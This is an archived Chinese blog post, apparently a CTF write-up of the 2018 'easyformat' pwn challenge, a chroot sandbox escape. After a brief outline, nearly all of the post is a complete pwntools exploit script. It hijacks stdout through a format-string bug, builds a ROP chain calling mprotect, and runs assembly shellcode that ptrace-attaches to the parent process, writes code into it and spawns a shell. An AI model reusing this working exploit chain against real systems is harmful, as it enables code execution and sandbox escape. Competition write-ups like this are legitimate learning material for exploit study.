---
title: 2018 铁人三项 西北赛区 easyformat // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2018-t3sec-Northwest-Division.html
published_at: '2018-07-03'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:f3a2afc512502c3a8fbbfd46ae9cf5e8077bcef48e847caf5e9476d2372e4ab5
---

> **原文标题**：2018 铁人三项 西北赛区 easyformat // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2018-t3sec-Northwest-Division.html>
> **发布日期**：2018-07-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20180704

放了好久了 一直没写,,,

## easyformat

这个题当时现场是没人做出来的，全国听说也只有两人…

这是一个沙箱逃逸题，chroot了 需要逃逸出来…

思路是：

首先通过fmt 进行指针劫持，然后构造rop，创建一段可以 shellcode的空间。之后通过 **ptrace**去附加父进程。

Ps: [libformatstr Python库地址](https://github.com/WinMin/Swings/tree/master/libformatstr)

```python
from libformatstr import *
from pwn import *
# from mypwn import *
# from zio import *

target = 'strace -f -o aa.txt ./format'

# p = zio(target)

def interact(io):
    def run_recv():
        while True:
            try:
                output = io.read_until_timeout(timeout=1)
                # print output
            except:
                return

    t1 = Thread(target=run_recv)
    t1.start()
    while True:
        d = raw_input()
        if d != '':
            io.writeline(d)

p=process('./format')
stdout=0x6CC300

f=FormatStr(isx64=1,autosort=False)
f[stdout+0xa0]=stdout
f[stdout+0x98]=stdout+0x30
f[stdout+0x50]=0x400BD0 # input function
f.dword(stdout+0xd8,0x4BF780-0x38)
# gdb attach `ps -aux|grep ./format$|awk '{print $2}'|sort -r`
raw_input('wait to debug')
p.writeline(f.payload(6))

#Now we are able to modify the whole struct of stdout.

with p.waitfor('Receiving all data') as h:
    with p.local(3):
        try:
            while True:
                if not p.recv():
                    break
        except EOFError:
            pass

context.arch='amd64'

# this is going to modify the page protection
payload='\x00'*0x20
payload+=p64(stdout+0x68) # new stack
payload+=p64(0)
payload+=p64(0x44ad50) # xchg eax, esp ; ret
payload+=p64(0x442fa9) # pop rdx ; pop rsi
payload+=p64(7)
payload+=p64(0x1000)
payload+=p64(0x4006b5) #pop rdi
payload+=p64(stdout&0xfffff000)
payload+=p64(0x400644) #add rsp, 0x10 ; pop rbx ; ret
payload+=p64(0xdeadbeef)
payload+=p64(stdout-0x10)
payload+=p64(0xdeadbeef)
payload+=p64(0x4405F0) #mprotect
payload+=p64(stdout+0xc0) # shellcode

# now we can execute our shellcode.
shellcode=asm('''
    xor	r9d, r9d
    xor	edi, edi
    mov r8d, 0xFFFFFFFF
    mov	ecx, 0x22
    mov	edx, 7
    mov	esi, 0x4000
    mov rax, 0x440510
    call rax

    mov rsi,rax
    xor rdi,rdi
    mov rdx,0x4000
    mov rax,rdi
    syscall
    jmp rsi

''')

payload+=shellcode

raw_input('wait to debug')
p.writeline(payload)

# bypass the chroot via ptrace
shellcode=asm('''
    xor	r9d, r9d
    xor	edi, edi
    mov r8d, 0xFFFFFFFF
    mov	ecx, 0x22
    mov	edx, 3
    mov	esi, 0x4000
    mov rax, 0x440510
    call rax
    mov rbp,rax
    add rax,0x3f00
    mov rsp,rax

    xor rax,rax
    mov al,110
    syscall

    mov r15,rax
    mov rsi,rax
    mov di,0x10
    xor r10,r10
    mov rdx,r10
    call ptrace

    xor rsi,rsi
    mov rdi,r15
    call wait

    call getaddr
    xor r12,r12
    mov rbx,r12
    mov rdx,0x43EFC0
    mov r14,rax

write:
    mov rdi,5
    mov r10,qword ptr [r14]
    mov rsi,r15
    call ptrace

    inc r12
    cmp r12,5
    add rdx,8
    add r14,8
    jnz write

    mov di,17
    mov rsi,r15
    xor rdx,rdx
    mov r10,rdx
    call ptrace

    xor rax,rax
    mov rdi,rax
    mov al,60
    syscall
ptrace:
    xor rax,rax
    mov al,0x65
    syscall
    ret

wait:

    xor     r10d, r10d
    movsxd  rdx, edx
    movsxd  rdi, edi
    mov     eax, 0x3D
    syscall
    ret

getaddr:
    lea rax,[rip+1]
    ret
'''+shellcraft.amd64.linux.sh())

raw_input('wait to debug')
p.writeline(shellcode.ljust(0x4000,'\x90'))

# p.interact()
p.interactive()
```

EOFCHECKSUM_OK
